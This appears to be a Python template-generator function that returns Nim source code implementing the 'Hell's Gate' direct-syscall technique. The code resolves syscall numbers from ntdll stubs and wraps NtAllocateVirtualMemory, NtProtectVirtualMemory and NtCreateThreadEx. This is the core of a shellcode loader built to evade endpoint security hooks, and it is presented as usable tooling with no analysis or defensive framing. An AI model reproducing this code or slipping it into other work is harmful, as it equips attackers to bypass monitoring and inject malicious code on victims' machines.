def hells_gate():
    return """

{.passC:"-masm=intel".}
{.passL: "modules/hellcall.obj".}

var NtAllocateVirtualMemorySSN* {.exportc.}: uint32
var NtProtectVirtualMemorySSN* {.exportc.}: uint32
var NtCreateThreadExSSN* {.exportc.}: uint32

proc ft_NtAllocateVirtualMemory(
    processHandle: HANDLE,
    baseAddress: ptr PVOID,
    zeroBits: ULONG_PTR,
    regionSize: ptr SIZE_T,
    allocationType: ULONG,
    protect: ULONG
): NTSTATUS {.cdecl, importc.}

proc ft_NtProtectVirtualMemory(
    processHandle: HANDLE,
    baseAddress: ptr pointer,
    regionSize: ptr SIZE_T,
    newProtect: ULONG,
    oldProtect: ptr ULONG
): NTSTATUS {.cdecl, importc.}

proc ft_NtCreateThreadEx(
    hThread: ptr HANDLE,
    desiredAccess: ULONG,
    objAttr: pointer,
    processHandle: HANDLE,
    startRoutine: pointer,
    argument: pointer,
    createFlags: ULONG,
    zeroBits: SIZE_T,
    stackSize: SIZE_T,
    maxStackSize: SIZE_T,
    attrList: pointer
): NTSTATUS {.cdecl, importc.}

proc ft_get_syscall_id(ft_func: string): uint32 =
    # Récupérer le module ntdll.dll chargé en mémoire
    let hNtdll = GetModuleHandleA("ntdll.dll")
    if hNtdll == 0:
        echo "ntdll.dll introuvable."
        return

    # Récupérer l'adresse de la fonction exportée
    let funcAddr = GetProcAddress(hNtdll, ft_func)
    if funcAddr == nil:
        echo "Fonction introuvable dans ntdll."
        return

    let basePtr = cast[ptr UncheckedArray[byte]](funcAddr)
    var syscall_id: uint32 = 0

    for i in 0 ..< 120:
        if basePtr[i]     == 0x4C and
            basePtr[i + 1] == 0x8B and
            basePtr[i + 2] == 0xD1 and
            basePtr[i + 3] == 0xB8:

            syscall_id =
                uint32(basePtr[i + 4]) or
                (uint32(basePtr[i + 5]) shl 8) or
                (uint32(basePtr[i + 6]) shl 16) or
                (uint32(basePtr[i + 7]) shl 24)
            break

    return syscall_id
    """
